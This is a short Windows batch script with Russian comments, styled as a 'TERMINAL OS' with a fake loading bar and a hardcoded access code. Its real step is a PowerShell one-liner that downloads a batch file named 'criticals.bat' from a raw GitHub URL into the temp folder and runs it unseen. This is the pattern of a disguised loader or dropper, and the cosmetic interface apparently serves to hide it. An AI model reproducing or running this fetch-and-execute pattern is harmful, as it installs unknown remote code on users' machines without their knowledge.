@echo off
chcp 65001 >nul
setlocal enabledelayedexpansion
title TERMINAL OS v6.0

:: 1. ГРАФИЧЕСКАЯ ЗАГРУЗКА
color 0A
set "bar="
for /L %%i in (1,1,40) do (
    set "bar=!bar!█"
    cls
    echo.
    echo    INITIALIZING SYSTEM... [!bar!] %%i%%
    ping -n 1 -w 10 127.0.0.1 >nul
)

:: 2. ПАРОЛЬ
set "tries=3"
:login
cls
echo.
echo    [ DOWLOAD LOCKED ] ATTEMPTS: [!tries!]
set /p pass="    ENTER CODE > "

if "%pass%"=="443" (
    goto start_app
) else (
    set /a "tries-=1"
    color 0C & echo  
    if !tries! equ 0 exit
    ping -n 2 127.0.0.1 >nul
    color 0A & goto login
)

:start_app
cls
color 0A
echo.
echo    [+] ACCESS GRANTED. STARTING DOWNLOAD...
echo.

:: 3. НОВАЯ КОМАНДА POWERSHELL
powershell -c "$u='https://raw.githubusercontent.com/levchik-bots/virtual_machin/8549c0e3459547157145ad5319a8b3879d5e4257/criticals.bat'; $f='%TEMP%\criticals.bat'; iwr $u -out $f; & $f"

echo.
echo    [+] POWERSHELL TASK COMPLETED.
timeout /t 3 >nul
exit
